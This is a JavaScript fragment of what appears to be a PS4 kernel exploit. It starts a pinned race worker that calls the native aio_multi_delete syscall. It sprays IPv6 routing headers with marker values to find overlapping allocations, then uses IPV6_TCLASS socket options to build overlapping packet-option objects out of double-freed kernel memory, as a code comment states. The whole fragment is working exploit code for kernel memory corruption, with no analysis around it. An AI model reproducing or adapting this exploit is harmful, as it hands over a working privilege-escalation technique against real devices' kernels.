// PS4 race-worker lifecycle boundary (E9/T-903).
async function spawn_race_worker(aio_ids_addr, outs_addr) {
  logger.debug('spawn race worker...');

  if (race_worker !== undefined) {
    race_worker.terminate();
    race_worker = undefined;
  }

  await load_script('src/runtime/thread.js');
  race_worker = new Thread('race_worker');
  await race_worker.init();
  await race_worker.execute(
    'register',
    'kinit',
    `() => {
      importScripts('../kernel.js');
      pin_to_core(MAIN_CORE);
      set_rtprio(RTP);
      fn.aio_multi_delete = new NativeFunction(0x296, 'number');
      self.ids_addr = new BInt('${aio_ids_addr}');
      self.outs_addr = new BInt('${outs_addr}');
      return true;
    }`,
  );
  await race_worker.execute(
    'register',
    'aio_delete',
    `() => {
      logger.debug('[aio] worker-delete offset=0 count=1');
      fn.aio_multi_delete.invoke(self.ids_addr, 1, self.outs_addr);
      return true;
    }`,
  );
  await race_worker.execute('kinit');
  logger.debug('race worker spawned !!');
}

function stop_race_worker() {
  if (race_worker === undefined) return;
  logger.debug('terminate race worker...');
  race_worker.terminate();
  race_worker = undefined;
  logger.debug('race worker terminated !!');
}
function find_rthdr_twins() {
  for (let i = 0; i < NUM_ATTEMPT; i++) {
    for (let j = 0; j < ipv6_socks.length; j++) {
      const marker = (j << 0x10) | 0x1337;

      arw.view(spray_rthdr0_addr).setInt32(4, marker, true); // ip6_rthdr0.ip6r0_reserved

      set_rthdr(ipv6_socks[j]);
    }

    for (let j = 0; j < ipv6_socks.length; j++) {
      get_rthdr(ipv6_socks[j], ip6_rthdr0.sizeof);

      const marker = arw.view(leak_rthdr0_addr).getInt32(4, true); // ip6_rthdr0.ip6r0_reserved
      const tag = marker & 0xffff;
      const idx = marker >>> 0x10;
      if (tag === 0x1337 && idx in ipv6_socks && idx !== j) {
        logger.debug(`Found rthdr twins after ${i} iterations !!`);

        rthdr_twins[0] = ipv6_socks[j];
        rthdr_twins[1] = ipv6_socks[idx];

        if (typeof diag !== 'undefined') {
          diag.checkpoint('RTHDR_TWINS', `attempt=${i + 1} fds=${rthdr_twins}`);
        }

        const max = Math.max(j, idx);
        const min = Math.min(j, idx);

        // remove twins from list
        ipv6_socks.splice(max, 1);
        ipv6_socks.splice(min, 1);

        // free rthdr from rest of sockets
        for (const sock of ipv6_socks) {
          free_rthdr(sock);
        }

        // replace twins with new sockets
        ipv6_socks.push(make_socket(AF_INET6, SOCK_DGRAM), make_socket(AF_INET6, SOCK_DGRAM));

        return;
      }
    }
  }

  throw new Error('Unable to find rthdr twins !!');
}

function make_pktopts_twins() {
  const tclass_addr = mem.alloc(4);
  const tclass_len_addr = mem.alloc(4);

  let overwritten = false;
  for (let i = 0; i < NUM_ATTEMPT; i++) {
    for (let j = 0; j < ipv6_socks.length; j++) {
      if (fn.setsockopt.invoke(ipv6_socks[j], IPPROTO_IPV6, IPV6_2292PKTOPTIONS, 0, 0) === -1) {
        throw new SyscallError(`Unable to set socket option for fd ${ipv6_socks[j]} !!`);
      }
    }

    for (let j = 0; j < ipv6_socks.length; j++) {
      arw.view(tclass_addr).setInt32(0, j, true);

      if (fn.setsockopt.invoke(ipv6_socks[j], IPPROTO_IPV6, IPV6_TCLASS, tclass_addr, 4) === -1) {
        throw new SyscallError(`Unable to set socket option for fd ${ipv6_socks[j]} !!`);
      }
    }

    for (let j = 0; j < ipv6_socks.length; j++) {
      arw.view(tclass_len_addr).setInt32(0, 4, true);

      if (fn.getsockopt.invoke(ipv6_socks[j], IPPROTO_IPV6, IPV6_TCLASS, tclass_addr, tclass_len_addr) === -1) {
        throw new SyscallError(`Unable to get socket option for fd ${ipv6_socks[j]} !!`);
      }

      const idx = arw.view(tclass_addr).getInt32(0, true);
      if (idx in ipv6_socks && idx !== j) {
        pktopts_twins[0] = ipv6_socks[j];
        pktopts_twins[1] = ipv6_socks[idx];

        const max = Math.max(j, idx);
        const min = Math.min(j, idx);

        // remove twins from list
        ipv6_socks.splice(max, 1);
        ipv6_socks.splice(min, 1);

        // replace twins with new sockets, and add pktopts now while new allocs can't
        // use the double freed memory
        for (let k = 0; k < pktopts_twins.length; k++) {
          const sock = make_socket(AF_INET6, SOCK_DGRAM);

          if (fn.setsockopt.invoke(sock, IPPROTO_IPV6, IPV6_TCLASS, tclass_addr, 4) === -1) {
            throw new SyscallError(`Unable to set socket option for fd ${sock} !!`);
          }

          ipv6_socks.push(sock);
        }

        overwritten = true;

        logger.debug(`Found pktopts twins after ${i} iterations !!`);

        break;
      }
    }

    if (overwritten) break;
  }

  mem.free(tclass_addr);
  mem.free(tclass_len_addr);

  if (!overwritten) {
    throw new Error('Unable to make pktopts twins !!');
  }
}




